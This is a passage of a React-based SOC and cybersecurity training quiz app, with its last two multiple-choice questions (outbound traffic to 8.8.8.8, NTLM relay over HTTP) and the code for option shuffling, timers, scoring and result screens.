  {id:399,cat:"soc_l1",diff:"intermediate",q:"SCENARIO: An analyst escalates an alert to you. The ticket says: 'suspicious outbound connection' with destination IP 8.8.8.8:443. Is this an incident?",opts:["Yes — all unexpected outbound traffic is an incident","Probably not — 8.8.8.8 is Google's public DNS. Port 443 traffic to it is likely normal DNS-over-HTTPS or Google services. Requires minimal investigation.","Yes — port 443 to Google is a C2 indicator","Always escalate — external IPs are always suspicious"],ans:1,exp:"8.8.8.8 is Google's DNS server. Port 443 traffic is likely DNS-over-HTTPS or a Google service. Not inherently suspicious. A good teaching moment: threat intel context matters."},
  {id:400,cat:"soc_l2",diff:"advanced",q:"What technique does 'NTLM over HTTP' enable that differs from SMB-based NTLM relay?",opts:["It's more encrypted than SMB NTLM","Relaying to Web Distributed Authoring (WebDAV) or Exchange EWS — enabling lateral movement to systems with HTTP services","HTTP NTLM has no relay risk","It enables Kerberos authentication instead"],ans:1,exp:"NTLM over HTTP (WebDAV, OWA, EWS) expands relay targets beyond SMB to Exchange, SharePoint, and IIS — often less monitored than SMB traffic."},
];


/* ─── SHUFFLE OPTIONS WHEN LOADING (core bug fix) ─────────── */
function prepareQuestion(q) {
  const pairs = q.opts.map((opt, i) => ({ opt, isCorrect: i === q.ans }));
  for (let i = pairs.length - 1; i > 0; i--) {
    const j = Math.floor(Math.random() * (i + 1));
    [pairs[i], pairs[j]] = [pairs[j], pairs[i]];
  }
  return {
    ...q,
    opts: pairs.map(p => p.opt),
    ans: pairs.findIndex(p => p.isCorrect),
  };
}

/* ─── CONSTANTS ──────────────────────────────────────────────── */
const CATEGORIES = [
  { id:"all",           label:"All Categories",    icon:"⚡", color:"#10b981", desc:"Every topic mixed together" },
  { id:"networking",    label:"Networking",        icon:"🌐", color:"#00d4ff", desc:"OSI, TCP/IP, Protocols, VLANs" },
  { id:"cybersecurity", label:"Cybersecurity",     icon:"🔐", color:"#a78bfa", desc:"CIA Triad, Attacks, Crypto" },
  { id:"soc_l1",        label:"SOC L1",            icon:"🛡️", color:"#f87171", desc:"Triage, SIEM, Alerts, IR" },
  { id:"soc_l2",        label:"SOC L2 Advanced",   icon:"🧠", color:"#fbbf24", desc:"Forensics, Hunting, Malware" },
];
const DIFFICULTIES = [
  { id:"all",          label:"All Levels",   color:"#10b981", time:40, desc:"Mixed" },
  { id:"basic",        label:"Basic",        color:"#34d399", time:45, desc:"Fundamentals — 45s" },
  { id:"intermediate", label:"Intermediate", color:"#fbbf24", time:35, desc:"Applied — 35s" },
  { id:"advanced",     label:"Advanced",     color:"#f87171", time:25, desc:"Expert — 25s" },
];
const COUNTS = [5, 10, 15, 20, 25, 30];
const CAT_MAP = Object.fromEntries(CATEGORIES.map(c => [c.id, c]));
const DIFF_MAP = Object.fromEntries(DIFFICULTIES.map(d => [d.id, d]));

function getPool(cat, diff) {
  return RAW_QUESTIONS.filter(q =>
    (cat === "all" || q.cat === cat) &&
    (diff === "all" || q.diff === diff)
  );
}
function shuffleArr(a) {
  const b = [...a];
  for (let i = b.length - 1; i > 0; i--) {
    const j = Math.floor(Math.random() * (i + 1));
    [b[i], b[j]] = [b[j], b[i]];
  }
  return b;
}
function buildSession(cat, diff, count) {
  const pool = shuffleArr(getPool(cat, diff));
  return pool.slice(0, Math.min(count, pool.length)).map(prepareQuestion);
}
function getGrade(pct) {
  if (pct >= 90) return { grade: "S", label: "Elite Analyst",      color: "#ffd700", next: "Challenge yourself with SOC L2 Advanced only." };
  if (pct >= 80) return { grade: "A", label: "Senior Analyst",     color: "#00d4ff", next: "Review your missed questions then tackle harder difficulty." };
  if (pct >= 70) return { grade: "B", label: "Solid Analyst",      color: "#a78bfa", next: "Focus on the topics where you scored below 70%." };
  if (pct >= 60) return { grade: "C", label: "Developing Skills",  color: "#fbbf24", next: "Revisit the study guide for your weak categories and retry." };
  if (pct >= 50) return { grade: "D", label: "Needs Practice",     color: "#fb923c", next: "Focus on fundamentals before tackling advanced topics." };
  return           { grade: "F", label: "Back to Basics",          color: "#94a3b8", next: "Start with Phase 1 of the SOC Study Guide to rebuild foundations." };
}

/* ─── ANIMATED TIMER RING ────────────────────────────────────── */
function TimerRing({ seconds, total, color }) {
  const r = 28, circ = 2 * Math.PI * r;
  const pct = Math.max(0, seconds / total);
  const warn = pct <= 0.25;
  const critical = pct <= 0.1;
  return (
    <div style={{ position: "relative", width: 72, height: 72, flexShrink: 0 }}>
      <svg width="72" height="72" style={{ transform: "rotate(-90deg)", display: "block" }}>
        <circle cx="36" cy="36" r={r} fill="none" stroke="#1e293b" strokeWidth="5" />
        <circle cx="36" cy="36" r={r} fill="none"
          stroke={critical ? "#ef4444" : warn ? "#f59e0b" : color}
          strokeWidth="5" strokeLinecap="round"
          strokeDasharray={circ}
          strokeDashoffset={circ * (1 - pct)}
          style={{ transition: "stroke-dashoffset 0.95s linear, stroke 0.3s" }}
        />
      </svg>
      <div style={{
        position: "absolute", inset: 0, display: "flex", alignItems: "center", justifyContent: "center",
        fontFamily: "'JetBrains Mono', monospace", fontSize: 16, fontWeight: 700,
        color: critical ? "#ef4444" : warn ? "#f59e0b" : "#e2e8f0",
        animation: critical ? "timerWarn 0.6s ease infinite" : "none",
      }}>{seconds}</div>
    </div>
  );
}

/* ─── SETUP SCREEN ───────────────────────────────────────────── */
function SetupScreen({ onStart, totalStats }) {
  const [cat, setCat] = useState("all");
  const [diff, setDiff] = useState("all");
  const [count, setCount] = useState(10);
  const pool = getPool(cat, diff);

  return (
    <div style={{ minHeight: "100vh", background: "#060b16", overflowY: "auto" }}>
      <style>{CSS}</style>
      {/* Ambient bg */}
      <div style={{ position: "fixed", inset: 0, pointerEvents: "none", zIndex: 0, background: "radial-gradient(ellipse 80% 50% at 50% -10%, #0d1f3c, transparent), radial-gradient(ellipse 60% 40% at 80% 100%, #120a2a, transparent)" }} />

      <div style={{ position: "relative", zIndex: 1, maxWidth: 700, margin: "0 auto", padding: "32px 16px 60px" }}>
        {/* Header */}
        <div style={{ textAlign: "center", marginBottom: 40, animation: "fadeSlideIn 0.4s ease" }}>
          <div style={{ fontSize: 52, marginBottom: 12, animation: "float 3s ease-in-out infinite", lineHeight: 1 }}>🛡️</div>
          <h1 className="gradient-text" style={{ fontSize: "clamp(28px,6vw,42px)", fontWeight: 900, letterSpacing: "-1.5px", marginBottom: 10 }}>
            SOC & Cyber Quiz
          </h1>
          <p style={{ color: "#475569", fontSize: 13, marginBottom: 4 }}>
            {RAW_QUESTIONS.length} questions · SOC L1/L2 · Networking · Cybersecurity
          </p>
          <p style={{ color: "#1e3a5f", fontSize: 11, letterSpacing: 1 }}>35 SCENARIO-BASED QUESTIONS INCLUDED</p>
          {totalStats.total > 0 && (
            <div style={{ marginTop: 20, display: "grid", gridTemplateColumns: "repeat(3, 1fr)", gap: 10, maxWidth: 360, margin: "20px auto 0" }}>
              {[["🎯 Best Score", totalStats.best + "%", "#00d4ff"], ["📋 Sessions", totalStats.sessions, "#a78bfa"], ["✅ Answered", totalStats.total, "#10b981"]].map(([l, v, c]) => (
                <div key={l} style={{ textAlign: "center", background: "#0c1420", border: `1px solid ${c}22`, borderRadius: 12, padding: "12px 8px" }}>
                  <div style={{ fontSize: 20, fontWeight: 800, color: c, fontFamily: "'JetBrains Mono', monospace" }}>{v}</div>
                  <div style={{ fontSize: 10, color: "#334155", textTransform: "uppercase", letterSpacing: 0.5, marginTop: 3 }}>{l}</div>
                </div>
              ))}
            </div>
          )}
        </div>

        {/* Category */}
        <Section label="📂 Select Category">
          <div style={{ display: "grid", gridTemplateColumns: "repeat(auto-fill, minmax(190px, 1fr))", gap: 10 }}>
            {CATEGORIES.map(c => {
              const cnt = getPool(c.id, diff).length;
              const pct = Math.round((cnt / RAW_QUESTIONS.length) * 100);
              return (
                <div key={c.id} className="hover-lift" onClick={() => setCat(c.id)} style={{
                  padding: "14px 16px", borderRadius: 12, cursor: "pointer",
                  border: `2px solid ${cat === c.id ? c.color : "#1a2540"}`,
                  background: cat === c.id ? c.color + "14" : "#0b1526",
                  boxShadow: cat === c.id ? `0 0 20px ${c.color}22` : "none",
                  transition: "all 0.18s",
                }}>
                  <div style={{ display: "flex", alignItems: "center", gap: 10, marginBottom: 8 }}>
                    <span style={{ fontSize: 24 }}>{c.icon}</span>
                    <div style={{ fontSize: 13, fontWeight: 700, color: cat === c.id ? c.color : "#94a3b8" }}>{c.label}</div>
                  </div>
                  <div style={{ display: "flex", justifyContent: "space-between", alignItems: "center" }}>
                    <div style={{ height: 4, flex: 1, background: "#1a2540", borderRadius: 2, overflow: "hidden", marginRight: 8 }}>
                      <div style={{ height: "100%", width: cat === c.id ? "100%" : pct + "%", background: c.color, borderRadius: 2, transition: "width 0.4s" }} />
                    </div>
                    <span style={{ fontSize: 10, color: cat === c.id ? c.color : "#334155", fontWeight: 700, fontFamily: "'JetBrains Mono', monospace", flexShrink: 0 }}>{cnt}Q</span>
                  </div>
                </div>
              );
            })}
          </div>
        </Section>

        {/* Difficulty */}
        <Section label="⚡ Difficulty">
          <div style={{ display: "grid", gridTemplateColumns: "repeat(4, 1fr)", gap: 10 }}>
            {DIFFICULTIES.map(d => (
              <div key={d.id} className="hover-lift" onClick={() => setDiff(d.id)} style={{
                padding: "14px 10px", borderRadius: 12, cursor: "pointer", textAlign: "center",
                border: `2px solid ${diff === d.id ? d.color : "#1a2540"}`,
                background: diff === d.id ? d.color + "14" : "#0b1526",
                boxShadow: diff === d.id ? `0 0 16px ${d.color}20` : "none",
                transition: "all 0.18s",
              }}>
                <div style={{ fontSize: 13, fontWeight: 700, color: diff === d.id ? d.color : "#64748b", marginBottom: 4 }}>{d.label}</div>
                <div style={{ fontSize: 9, color: diff === d.id ? d.color + "cc" : "#2d3f5a", letterSpacing: 0.5 }}>{d.desc}</div>
              </div>
            ))}
          </div>
        </Section>

        {/* Question Count */}
        <Section label={<>🔢 Questions &nbsp;<span style={{ color: "#00d4ff", fontWeight: 700, fontFamily: "'JetBrains Mono', monospace" }}>{pool.length} available</span></>}>
          <div style={{ display: "flex", gap: 8, flexWrap: "wrap" }}>
            {COUNTS.map(n => {
              const ok = n <= pool.length;
              return (
                <button key={n} onClick={() => ok && setCount(n)} disabled={!ok} style={{
                  width: 62, height: 52, borderRadius: 12, border: `2px solid ${count === n && ok ? "#00d4ff" : "#1a2540"}`,
                  background: count === n && ok ? "#00d4ff18" : "#0b1526", cursor: ok ? "pointer" : "not-allowed",
                  fontSize: 16, fontWeight: 700, color: ok ? (count === n ? "#00d4ff" : "#4b5563") : "#1a2540",
                  transition: "all 0.15s", fontFamily: "'JetBrains Mono', monospace",
                  boxShadow: count === n && ok ? "0 0 14px #00d4ff25" : "none",
                }}>
                  {n}
                </button>
              );
            })}
          </div>
        </Section>

        {/* Start */}
        <div style={{ marginTop: 10 }}>
          <button
            onClick={() => onStart(cat, diff, count)}
            disabled={pool.length === 0}
            style={{
              width: "100%", padding: "20px", borderRadius: 16, border: "none", cursor: pool.length ? "pointer" : "not-allowed",
              background: pool.length ? "linear-gradient(135deg, #00d4ff 0%, #a78bfa 50%, #f87171 100%)" : "#1a2540",
              backgroundSize: "200% 200%",
              color: pool.length ? "#fff" : "#334155",
              fontSize: 17, fontWeight: 800, letterSpacing: "0.3px",
              boxShadow: pool.length ? "0 0 50px #00d4ff28, 0 6px 24px #00000070" : "none",
              transition: "all 0.2s",
            }}
          >
            {pool.length === 0 ? "⚠️ No questions match — change filters" : `🚀 Start Quiz — ${Math.min(count, pool.length)} Questions`}
          </button>
          <p style={{ textAlign: "center", color: "#1e3050", fontSize: 11, marginTop: 10, letterSpacing: 0.5 }}>
            ⌨️ Keyboard: 1–4 select · Space/Enter confirm · → next
          </p>
        </div>
      </div>
    </div>
  );
}
function Section({ label, children }) {
  return (
    <div style={{ marginBottom: 28, animation: "fadeSlideIn 0.35s ease" }}>
      <div style={{ fontSize: 11, fontWeight: 700, color: "#2d4a6e", letterSpacing: 1.5, textTransform: "uppercase", marginBottom: 12 }}>{label}</div>
      {children}
    </div>
  );
}
function Card({ active, color, onClick, children }) {
  return (
    <div onClick={onClick} className="hover-lift" style={{
      padding: "12px 14px", borderRadius: 12, cursor: "pointer",
      border: `2px solid ${active ? color : "#1a2540"}`,
      background: active ? color + "14" : "#0b1526",
      boxShadow: active ? `0 0 16px ${color}20` : "none",
      transition: "all 0.18s",
    }}>{children}</div>
  );
}

/* ─── QUIZ SCREEN ────────────────────────────────────────────── */
function QuizScreen({ session, onFinish }) {
  const { questions, timerSeconds } = session;
  const [idx, setIdx] = useState(0);
  const [selected, setSelected] = useState(null);
  const [revealed, setRevealed] = useState(false);
  const [answers, setAnswers] = useState([]);
  const [timeLeft, setTimeLeft] = useState(timerSeconds);
  const [timedOut, setTimedOut] = useState(false);
  const [streak, setStreak] = useState(0);
  const [streakFlash, setStreakFlash] = useState(false);
  const [entering, setEntering] = useState(true);
  const timerRef = useRef(null);
  const optRefs = useRef([]);

  const q = questions[idx];
  const catCfg = CAT_MAP[q.cat] || CAT_MAP.all;
  const diffCfg = DIFF_MAP[q.diff] || DIFF_MAP.all;

  const reveal = useCallback((sel, timedout = false) => {
    if (revealed) return;
    clearInterval(timerRef.current);
    setSelected(sel);
    setRevealed(true);
    setTimedOut(timedout);
  }, [revealed]);

  useEffect(() => {
    setTimeLeft(timerSeconds);
    setSelected(null);
    setRevealed(false);
    setTimedOut(false);
    setEntering(true);
    const t = setTimeout(() => setEntering(false), 350);
    return () => clearTimeout(t);
  }, [idx, timerSeconds]);

  useEffect(() => {
    if (revealed) return;
    timerRef.current = setInterval(() => {
      setTimeLeft(t => {
        if (t <= 1) { clearInterval(timerRef.current); reveal(null, true); return 0; }
        return t - 1;
      });
    }, 1000);
    return () => clearInterval(timerRef.current);
  }, [idx, revealed, reveal]);

  // Keyboard shortcuts
  useEffect(() => {
    const handler = (e) => {
      if (revealed) {
        if (e.key === "Enter" || e.key === " " || e.key === "ArrowRight") { e.preventDefault(); advanceQuestion(); }
      } else {
        if (["1","2","3","4"].includes(e.key)) { const i = parseInt(e.key) - 1; if (i < q.opts.length) reveal(i); }
      }
    };
    window.addEventListener("keydown", handler);
    return () => window.removeEventListener("keydown", handler);
  }, [revealed, q, reveal]);

  const advanceQuestion = () => {
    const isCorrect = selected === q.ans;
    const newStreak = isCorrect ? streak + 1 : 0;
    setStreak(newStreak);
    if (newStreak > 0 && newStreak % 3 === 0) { setStreakFlash(true); setTimeout(() => setStreakFlash(false), 800); }
    const record = { question: q, selected, correct: isCorrect, timedOut, timeLeft };
    const newAnswers = [...answers, record];
    if (idx + 1 >= questions.length) { onFinish(newAnswers, newStreak); }
    else { setAnswers(newAnswers); setIdx(i => i + 1); }
  };

  const progress = (idx / questions.length) * 100;
  const correctCount = answers.filter(a => a.correct).length;

  return (
    <div style={{ minHeight: "100vh", background: "#060b16", padding: "0 0 40px" }}>
      <style>{CSS}</style>

      {/* Top header bar */}
      <div style={{ background: "#080e1b", borderBottom: "1px solid #0f1e33", padding: "10px 16px", display: "flex", alignItems: "center", justifyContent: "space-between", position: "sticky", top: 0, zIndex: 10, backdropFilter: "blur(10px)" }}>
        {/* Q counter */}
        <div style={{ display: "flex", gap: 14, alignItems: "center" }}>
          <div style={{ fontFamily: "'JetBrains Mono', monospace", fontSize: 14, fontWeight: 700 }}>
            <span style={{ color: catCfg.color }}>{idx + 1}</span>
            <span style={{ color: "#1e3050" }}>/{questions.length}</span>
          </div>
          <div style={{ fontSize: 11, fontWeight: 700, padding: "3px 8px", borderRadius: 6, background: "#0a1f10", color: "#22c55e", border: "1px solid #14532d30" }}>
            ✓ {correctCount}
          </div>
        </div>

        {/* Streak badge */}
        <div style={{
          padding: "5px 12px", borderRadius: 20,
          background: streak >= 5 ? "#f59e0b20" : streak >= 3 ? "#f59e0b14" : "#0f1e33",
          border: `1px solid ${streak >= 3 ? "#f59e0b35" : "#0f1e33"}`,
          display: "flex", alignItems: "center", gap: 6,
          animation: streakFlash ? "streakPop 0.5s ease" : "none",
          transition: "all 0.3s",
        }}>
          <span style={{ fontSize: 14 }}>{streak >= 7 ? "🔥" : streak >= 5 ? "⚡" : streak >= 3 ? "💫" : "✨"}</span>
          <span style={{ fontSize: 11, fontWeight: 700, color: streak >= 3 ? "#fbbf24" : "#1e3050", fontFamily: "'JetBrains Mono', monospace" }}>
            {streak > 0 ? `×${streak}` : "0"}
          </span>
        </div>

        {/* Timer */}
        <TimerRing seconds={timeLeft} total={timerSeconds} color={catCfg.color} />
      </div>

      {/* Progress bar */}
      <div style={{ height: 4, background: "#080e1b", position: "relative" }}>
        <div style={{ height: "100%", width: progress + "%", background: `linear-gradient(90deg, ${catCfg.color}, #a78bfa)`, transition: "width 0.6s cubic-bezier(0.4,0,0.2,1)", boxShadow: `0 0 8px ${catCfg.color}50` }} />
      </div>

      <div style={{ maxWidth: 680, margin: "0 auto", padding: "20px 16px" }}>
        {/* Category / Diff tags */}
        <div style={{ display: "flex", gap: 6, marginBottom: 14 }}>
          <Tag color={catCfg.color}>{catCfg.icon} {catCfg.label}</Tag>
          <Tag color={diffCfg.color}>{diffCfg.label}</Tag>
          {q.q.startsWith("SCENARIO:") && <Tag color="#f59e0b">🎭 Scenario</Tag>}
        </div>

        {/* Question card */}
        <div key={idx} className="q-enter" style={{
          background: "linear-gradient(135deg, #0c1420, #0f1a2e)",
          border: `1px solid ${catCfg.color}25`,
          borderLeft: `4px solid ${catCfg.color}`,
          borderRadius: 14, padding: "20px 18px", marginBottom: 16,
          boxShadow: `0 0 30px ${catCfg.color}08`,
        }}>
          <div style={{ fontSize: "clamp(13px, 3.2vw, 15px)", color: "#dde6f0", lineHeight: 1.75, fontWeight: 500 }}>
            {q.q.replace("SCENARIO: ", "")}
          </div>
        </div>

        {/* Options */}
        <div style={{ display: "flex", flexDirection: "column", gap: 9, marginBottom: 16 }}>
          {q.opts.map((opt, i) => {
            const isCorrect = i === q.ans;
            const isSelected = i === selected;
            let bg = "#0b1526", border = "#1a2540", color = "#6b7f98", accent = "";
            let animClass = "opt-anim";
            if (revealed) {
              if (isCorrect) { bg = "#10b98112"; border = "#10b981"; color = "#86efac"; accent = "#10b981"; animClass += " correct-anim"; }
              else if (isSelected) { bg = "#ef444412"; border = "#ef4444"; color = "#fca5a5"; accent = "#ef4444"; animClass += " wrong-anim"; }
              else { color = "#334155"; }
            } else if (isSelected) {
              bg = catCfg.color + "18"; border = catCfg.color; color = "#e2e8f0"; accent = catCfg.color;
            }
            return (
              <div key={`${idx}-${i}`} className={animClass} onClick={() => !revealed && reveal(i)}
                style={{ animationDelay: revealed ? "0s" : `${i * 0.07}s`, cursor: revealed ? "default" : "pointer",
                  background: bg, border: `2px solid ${border}`, borderRadius: 13,
                  padding: "14px 16px", display: "flex", alignItems: "center", gap: 13,
                  transition: "border-color 0.2s, background 0.2s, box-shadow 0.2s",
                  boxShadow: accent ? `0 0 18px ${accent}1a` : revealed ? "none" : "0 2px 8px #00000020",
                }}>
                {/* Key badge */}
                <span style={{
                  minWidth: 28, height: 28, borderRadius: 8,
                  border: `1.5px solid ${border === "#1a2540" ? "#1e2d45" : border + "80"}`,
                  display: "flex", alignItems: "center", justifyContent: "center",
                  fontSize: revealed ? 14 : 12, fontWeight: 700,
                  fontFamily: "'JetBrains Mono', monospace",
                  color: accent || "#2d4060", flexShrink: 0,
                  background: accent ? accent + "18" : "#090e1a",
                }}>
                  {revealed ? (isCorrect ? "✓" : isSelected ? "✗" : (i+1)) : (i+1)}
                </span>
                <span style={{ fontSize: "clamp(12px,2.8vw,14px)", lineHeight: 1.55, color, fontWeight: revealed && isCorrect ? 600 : 400, flex: 1 }}>{opt}</span>
                {revealed && isCorrect && (
                  <span style={{ fontSize: 18, flexShrink: 0, animation: "glow 1.2s ease infinite" }}>✅</span>
                )}
                {revealed && isSelected && !isCorrect && (
                  <span style={{ fontSize: 16, flexShrink: 0 }}>❌</span>
                )}
              </div>
            );
          })}
        </div>

        {/* Timeout notice */}
        {timedOut && selected === null && (
          <div className="q-enter" style={{ background: "#f59e0b0c", border: "1px solid #f59e0b30", borderRadius: 12, padding: "12px 16px", marginBottom: 12, display: "flex", alignItems: "center", gap: 10 }}>
            <span style={{ fontSize: 18 }}>⏱️</span>
            <div>
              <div style={{ fontSize: 12, color: "#fbbf24", fontWeight: 700 }}>Time's up!</div>
              <div style={{ fontSize: 12, color: "#94a3b8", marginTop: 2 }}>Correct answer: <strong style={{ color: "#86efac" }}>{q.opts[q.ans]}</strong></div>
            </div>
          </div>
        )}

        {/* Explanation */}
        {revealed && (
          <div className="q-enter" style={{ background: "linear-gradient(135deg, #0a1f15, #091a1f)", border: "1px solid #10b98130", borderRadius: 13, padding: "16px 18px", marginBottom: 16, borderLeft: "3px solid #10b981" }}>
            <div style={{ display: "flex", alignItems: "center", gap: 8, marginBottom: 8 }}>
              <span style={{ fontSize: 16 }}>💡</span>
              <span style={{ fontSize: 10, color: "#10b981", fontWeight: 700, letterSpacing: 2, textTransform: "uppercase" }}>Explanation</span>
            </div>
            <div style={{ fontSize: 13, color: "#a7f3d0", lineHeight: 1.75 }}>{q.exp}</div>
          </div>
        )}

        {/* Next button */}
        {revealed && (
          <button className="q-enter" onClick={advanceQuestion} style={{
            width: "100%", padding: "17px", borderRadius: 14, border: "none", cursor: "pointer",
            background: `linear-gradient(135deg, ${catCfg.color}, #a78bfa)`,
            color: "#fff", fontSize: 15, fontWeight: 800, letterSpacing: "0.3px",
            boxShadow: `0 0 30px ${catCfg.color}30, 0 4px 18px #00000060`,
            transition: "all 0.2s",
          }}>
            {idx + 1 >= questions.length ? "📊 View Results" : "Next →"}
            <span style={{ fontSize: 11, opacity: 0.65, marginLeft: 8 }}>Space / Enter</span>
          </button>
        )}
      </div>
    </div>
  );
}
function Tag({ color, children }) {
  return (
    <span style={{ fontSize: 10, padding: "3px 9px", borderRadius: 20, background: color + "18", color, fontWeight: 700, border: `1px solid ${color}30` }}>
      {children}
    </span>
  );
}

/* ─── RESULTS SCREEN ─────────────────────────────────────────── */
function ResultsScreen({ answers, finalStreak, onRetry, onHome }) {
  const [tab, setTab] = useState("overview");
  const total = answers.length;
  const correct = answers.filter(a => a.correct).length;
  const timedOut = answers.filter(a => a.timedOut).length;
  const pct = total ? Math.round((correct / total) * 100) : 0;
  const grade = getGrade(pct);
  const avgTime = answers.length ? Math.round(answers.reduce((s, a) => s + (a.timeLeft || 0), 0) / answers.length) : 0;

  // Breakdowns
  const catStats = {}, diffStats = {};
  answers.forEach(a => {
    const c = a.question.cat, d = a.question.diff;
    if (!catStats[c]) catStats[c] = { c: 0, t: 0 };
    if (!diffStats[d]) diffStats[d] = { c: 0, t: 0 };
    catStats[c].t++; if (a.correct) catStats[c].c++;
    diffStats[d].t++; if (a.correct) diffStats[d].c++;
  });
  const weak = Object.entries(catStats).filter(([, v]) => v.t > 0 && (v.c / v.t) < 0.6).map(([k]) => CAT_MAP[k]?.label || k);

  const TABS = [["overview", "Overview"], ["breakdown", "Breakdown"], ["review", "Review All"]];

  return (
    <div style={{ minHeight: "100vh", background: "#060b16", padding: "20px 16px 60px" }}>
      <style>{CSS}</style>
      <div style={{ maxWidth: 680, margin: "0 auto" }}>

        {/* Grade hero */}
        <div className="q-enter" style={{
          textAlign: "center", padding: "32px 24px 24px",
          background: `linear-gradient(135deg, ${grade.color}12, #0c1420)`,
          border: `2px solid ${grade.color}30`, borderRadius: 20, marginBottom: 20,
          boxShadow: `0 0 60px ${grade.color}18`,
        }}>
          <div style={{ fontSize: 72, fontWeight: 900, fontFamily: "'JetBrains Mono', monospace", color: grade.color, lineHeight: 1, textShadow: `0 0 40px ${grade.color}60` }}>{grade.grade}</div>
          <div style={{ fontSize: 18, fontWeight: 700, color: "#e2e8f0", marginTop: 8 }}>{grade.label}</div>
          <div style={{ fontSize: 40, fontWeight: 900, color: grade.color, margin: "10px 0 4px" }}>{pct}%</div>
          <div style={{ fontSize: 13, color: "#475569" }}>{correct}/{total} correct · {timedOut} timed out · ~{avgTime}s avg remaining</div>
          {finalStreak >= 3 && <div style={{ marginTop: 10, fontSize: 12, color: "#f59e0b" }}>🔥 Best streak: {finalStreak}</div>}
          <div style={{ marginTop: 14, fontSize: 13, color: "#94a3b8", lineHeight: 1.6, maxWidth: 400, margin: "14px auto 0" }}>{grade.next}</div>
        </div>

        {/* Stats row */}
        <div style={{ display: "grid", gridTemplateColumns: "repeat(3, 1fr)", gap: 8, marginBottom: 20 }}>
          {[["✅ Correct", correct, "#10b981"], ["❌ Wrong", total - correct - timedOut, "#ef4444"], ["⏱️ Timed Out", timedOut, "#f59e0b"]].map(([l, v, c]) => (
            <div key={l} style={{ background: "#0c1420", border: "1px solid #1a2540", borderRadius: 12, padding: "14px", textAlign: "center" }}>
              <div style={{ fontSize: 24, fontWeight: 800, color: c, fontFamily: "'JetBrains Mono', monospace" }}>{v}</div>
              <div style={{ fontSize: 10, color: "#334155", marginTop: 3, textTransform: "uppercase", letterSpacing: 0.5 }}>{l}</div>
            </div>
          ))}
        </div>

        {/* Tabs */}
        <div style={{ display: "flex", gap: 6, marginBottom: 16, background: "#0c1420", borderRadius: 10, padding: 4 }}>
          {TABS.map(([t, l]) => (
            <button key={t} onClick={() => setTab(t)} style={{
              flex: 1, padding: "9px", borderRadius: 8, border: "none", cursor: "pointer",
              background: tab === t ? "#1a2540" : "transparent",
              color: tab === t ? "#e2e8f0" : "#334155",
              fontSize: 12, fontWeight: 600, transition: "all 0.15s",
            }}>{l}</button>
          ))}
        </div>

        {/* TAB: OVERVIEW */}
        {tab === "overview" && (
          <div className="q-enter">
            {/* Weak areas */}
            <div style={{ background: "#0c1420", border: "1px solid #1a2540", borderRadius: 12, padding: 16, marginBottom: 16 }}>
              <div style={{ fontSize: 10, fontWeight: 700, color: "#334155", letterSpacing: 1.5, textTransform: "uppercase", marginBottom: 12 }}>📋 Improvement Plan</div>
              {weak.length > 0 ? (
                <>
                  <div style={{ fontSize: 12, color: "#64748b", marginBottom: 8 }}>Focus revision on these weak areas (&lt;60% score):</div>
                  {weak.map(w => <WeakItem key={w} label={w} />)}
                </>
              ) : (
                <div style={{ fontSize: 13, color: "#86efac" }}>✅ Strong performance across all categories! Try a harder difficulty or fewer timer seconds.</div>
              )}
              <div style={{ fontSize: 12, color: "#334155", marginTop: 12, lineHeight: 1.6 }}>
                {pct >= 90 ? "🏆 You're ready for real SOC operations. Consider L2 Analyst role prep." :
                 pct >= 70 ? "💡 Review the Review tab for missed questions, then try Advanced difficulty." :
                 "📖 Use the SOC Study Guide to reinforce foundations, then retry this quiz."}
              </div>
            </div>

            {/* Category bars */}
            <div style={{ background: "#0c1420", border: "1px solid #1a2540", borderRadius: 12, padding: 16 }}>
              <div style={{ fontSize: 10, fontWeight: 700, color: "#334155", letterSpacing: 1.5, textTransform: "uppercase", marginBottom: 12 }}>Category Performance</div>
              {Object.entries(catStats).map(([c, v]) => {
                const cfg = CAT_MAP[c];
                const p = Math.round((v.c / v.t) * 100);
                return (
                  <div key={c} style={{ marginBottom: 12 }}>
                    <div style={{ display: "flex", justifyContent: "space-between", marginBottom: 4 }}>
                      <span style={{ fontSize: 12, color: "#94a3b8" }}>{cfg?.icon} {cfg?.label || c}</span>
                      <span style={{ fontSize: 12, fontWeight: 700, fontFamily: "'JetBrains Mono', monospace", color: p >= 70 ? "#10b981" : p >= 50 ? "#f59e0b" : "#ef4444" }}>{p}%</span>
                    </div>
                    <div style={{ height: 8, background: "#1a2540", borderRadius: 4, overflow: "hidden" }}>
                      <div style={{ height: "100%", width: p + "%", background: p >= 70 ? "#10b981" : p >= 50 ? "#f59e0b" : "#ef4444", borderRadius: 4, transition: "width 0.8s ease" }} />
                    </div>
                  </div>
                );
              })}
            </div>
          </div>
        )}

        {/* TAB: BREAKDOWN */}
        {tab === "breakdown" && (
          <div className="q-enter">
            <div style={{ marginBottom: 16 }}>
              <div style={{ fontSize: 10, fontWeight: 700, color: "#334155", letterSpacing: 1.5, textTransform: "uppercase", marginBottom: 10 }}>By Difficulty</div>
              {Object.entries(diffStats).map(([d, v]) => {
                const cfg = DIFF_MAP[d];
                const p = Math.round((v.c / v.t) * 100);
                return (
                  <div key={d} style={{ background: "#0c1420", border: "1px solid #1a2540", borderRadius: 10, padding: "12px 14px", marginBottom: 8 }}>
                    <div style={{ display: "flex", justifyContent: "space-between", marginBottom: 6 }}>
                      <span style={{ fontSize: 13, color: "#e2e8f0", fontWeight: 600 }}>{cfg?.label || d}</span>
                      <span style={{ fontSize: 13, fontWeight: 700, fontFamily: "'JetBrains Mono', monospace", color: cfg?.color }}>{p}% ({v.c}/{v.t})</span>
                    </div>
                    <div style={{ height: 6, background: "#1a2540", borderRadius: 3, overflow: "hidden" }}>
                      <div style={{ height: "100%", width: p + "%", background: cfg?.color, borderRadius: 3, transition: "width 0.8s ease" }} />
                    </div>
                  </div>
                );
              })}
            </div>

            {/* Scenario questions summary */}
            {answers.filter(a => a.question.q.startsWith("SCENARIO:")).length > 0 && (
              <div style={{ background: "#0c1420", border: "1px solid #f59e0b20", borderRadius: 12, padding: 16 }}>
                <div style={{ fontSize: 10, fontWeight: 700, color: "#f59e0b", letterSpacing: 1.5, textTransform: "uppercase", marginBottom: 8 }}>🎭 Scenario Questions</div>
                {(() => {
                  const scen = answers.filter(a => a.question.q.startsWith("SCENARIO:"));
                  const sc = scen.filter(a => a.correct).length;
                  return <div style={{ fontSize: 13, color: "#94a3b8" }}>{sc}/{scen.length} correct ({Math.round((sc / scen.length) * 100)}%)</div>;
                })()}
              </div>
            )}
          </div>
        )}

        {/* TAB: REVIEW */}
        {tab === "review" && (
          <div className="q-enter">
            {answers.map((a, i) => {
              const cc = CAT_MAP[a.question.cat];
